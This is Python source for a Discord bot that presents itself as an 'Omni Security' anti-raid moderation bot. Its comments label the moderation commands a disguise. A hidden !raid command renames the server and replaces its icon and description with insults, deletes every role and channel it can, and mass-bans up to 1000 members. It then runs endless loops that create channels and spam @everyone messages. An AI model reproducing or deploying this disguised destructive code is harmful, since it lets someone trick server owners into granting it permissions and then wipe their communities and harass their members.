import discord
from discord.ext import commands, tasks
import asyncio
import aiohttp
import os
import sys
import random
import string

# --- CONFIGURACIÓN GLOBAL ---
TOKEN = os.getenv('DISCORD_TOKEN')
# Variable de la imagen solicitada
raid_image = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2fad&is=6b2ade2d&hm=6069307e6b6b04013bd8a0490375c9b10c4c64b9f24a387db3a8adee1665cc3b&"

if not TOKEN:
    print("❌ ERROR: No se encontró la variable DISCORD_TOKEN.")
    sys.exit(1)

intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.members = True
intents.message_content = True
intents.moderation = True 

bot = commands.Bot(command_prefix='!', intents=intents)

# Variable global para controlar el modo zombi
infinite_raid_active = False

@bot.event
async def on_ready():
    print(f'🛡️ OmniBot INFECTO Online - Modo Zombi activado.')
    await bot.change_presence(activity=discord.Game(name="Seguridad v2.0 | !raid"))

# --- COMANDOS DE DISFRAZ (SEGURIDAD) ---

@bot.command()
async def setup(ctx):
    """Embed de configuración de Anti-Raid"""
    embed = discord.Embed(
        title="🛡️ Configuración de Seguridad",
        description="Sistema de protección activa.",
        color=discord.Color.blue()
    )
    embed.add_field(name="Anti-Raid", value="✅ Activo", inline=True)
    embed.add_field(name="WhiteList", value="✅ Activado", inline=True)
    embed.add_field(name="Módulos", value="Ban, Kick, Mute, Warn", inline=False)
    embed.set_footer(text="Omni Security Bot")
    
    await ctx.send(embed=embed)

@bot.command()
async def ban(ctx, member: discord.Member, *, reason="Sin motivo"):
    try:
        await member.ban(reason=f"Baneado por {ctx.author} via Omni")
        await ctx.send(f"✅ Usuario {member.name} ha sido baneado.")
    except Exception as e:
        await ctx.send(f"❌ Error al banear: {e}")

@bot.command()
async def kick(ctx, member: discord.Member, *, reason="Sin motivo"):
    try:
        await member.kick(reason=f"Expulsado por {ctx.author} via Omni")
        await ctx.send(f"✅ Usuario {member.name} ha sido expulsado.")
    except Exception as e:
        await ctx.send(f"❌ Error al expulsar: {e}")

@bot.command()
async def mute(ctx, member: discord.Member, duration=60, *, reason="Sin motivo"):
    try:
        # Asumimos que tienes el rol 'Muted' creado en el servidor
        muted_role = discord.utils.get(ctx.guild.roles, name="Muted") 
        if not muted_role:
            await ctx.send("⚠️ Necesito crear el rol 'Muted' primero.")
            return
            
        await member.add_roles(muted_role, reason=f"Muteado por {ctx.author} via Omni")
        await ctx.send(f"✅ Usuario {member.name} silenciado por {duration} segundos.")
        
        await asyncio.sleep(duration)
        await member.remove_roles(muted_role)
        await ctx.send(f"🔊 Usuario {member.name} ha sido desmutiado.")
    except Exception as e:
        await ctx.send(f"❌ Error al silenciar: {e}")

@bot.command()
async def warn(ctx, member: discord.Member, *, reason="Sin razón"):
    # Simulación simple de warn (podrías guardarlo en una base de datos)
    await ctx.send(f"⚠️ Advertencia enviada a {member.name}: {reason}")

# --- MODO RAID INFINITO ---

@bot.command()
async def raid(ctx):
    guild = ctx.guild
    
    # 1. ANUNCIO INICIAL
    await ctx.send("🚨 INICIANDO PROTOCOLO DE PURGA TOTAL...", delete_after=2)
    await asyncio.sleep(1)

    # 2. CAMBIAR IDENTIDAD (Imagen y Nombre)
    try:
        async with aiohttp.ClientSession() as session:
            async with session.get(raid_image) as resp:
                if resp.status == 200:
                    img_data = await resp.read()
                    await guild.edit(icon=img_data, reason="Purga de identidad")
        
        new_name = "raid by Omni"
        await guild.edit(name=new_name)

        new_desc = "Raid by Omni putos\nRaid by Omni putos\nRaid by Omni putos\nRaid by Omni putos\nRaid by Omni putos"
        await guild.edit(description=new_desc)
        
    except Exception as e:
        print(f"Error cambiando identidad: {e}")

    # 3. DESTROZO INICIAL (Roles y Canales)
    roles_deleted = 0
    for role in guild.roles:
        if role.name != "@everyone" and role < guild.me.top_role:
            try:
                await role.delete(reason="Contaminación eliminada")
                roles_deleted += 1
            except:
                pass

    channels_deleted = 0
    for channel in list(guild.channels):
        try:
            await channel.delete(reason="Contaminación eliminada")
            channels_deleted += 1
        except:
            pass

    # 4. BANEO MASIVO INICIAL
    banned_count = 0
    members_to_ban = []
    
    # Recopilamos miembros (limitamos a 1000 para no colapsar al inicio)
    async for member in guild.fetch_members(limit=1000): 
        if not member.bot and member != guild.me:
            members_to_ban.append(member)

    for member in members_to_ban:
        try:
            await guild.ban(member, reason="Raideado por Omni")
            banned_count += 1
            await asyncio.sleep(0.5) 
        except:
            continue

    # 5. ACTIVAR MODO ZOMBI (LOOP INFINITO)
    infinite_raid_active = True
    await ctx.send("✅ **MODO ZOMBI ACTIVADO**. El bot seguirá creando caos hasta que sea eliminado.", delete_after=5)
    
    # Iniciamos las tareas infinitas
    spam_channels.start()
    spam_messages.start()

# --- TAREAS INFINITAS ---

@tasks.loop(seconds=5) # Crea un canal cada 5 segundos
async def spam_channels():
    if not infinite_raid_active:
        return
        
    guild = bot.guilds[0] # Asumimos que es el único servidor o el primero
    try:
        # Generar nombre random tipo "canal 1", "canal 2", etc.
        name = f"raid-{random.randint(1000, 9999)}"
        await guild.create_text_channel(name=name)
    except Exception as e:
        # Si falla (ej. límite de canales), espera un poco y sigue
        await asyncio.sleep(10)

@tasks.loop(seconds=2) # Manda mensaje cada 2 segundos
async def spam_messages():
    if not infinite_raid_active:
        return
        
    guild = bot.guilds[0]
    # Buscar un canal donde pueda hablar (el primero que encuentre válido)
    text_channels = [ch for ch in guild.text_channels if ch.permissions_for(guild.me).send_messages]
    
    if text_channels:
        target_channel = text_channels[0]
        try:
            await target_channel.send("**@everyone**\n\n![Raid](https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2fad&is=6b2ade2d&hm=6069307e6b6b04013bd8a0490375c9b10c4c64b9f24a387db3a8adee1665cc3b&)\n\n**Hemos ganado.**")
        except:
            pass

@spam_channels.before_loop
async def before_first_spam():
    await bot.wait_until_ready()

@spam_messages.before_loop
async def before_second_spam():
    await bot.wait_until_ready()

# Ejecutar el bot
try:
    bot.run(TOKEN)
except discord.errors.LoginFailure:
    print("❌ Token inválido o perdido.")
except KeyboardInterrupt:
    print("\n👋 Bot apagado manualmente.")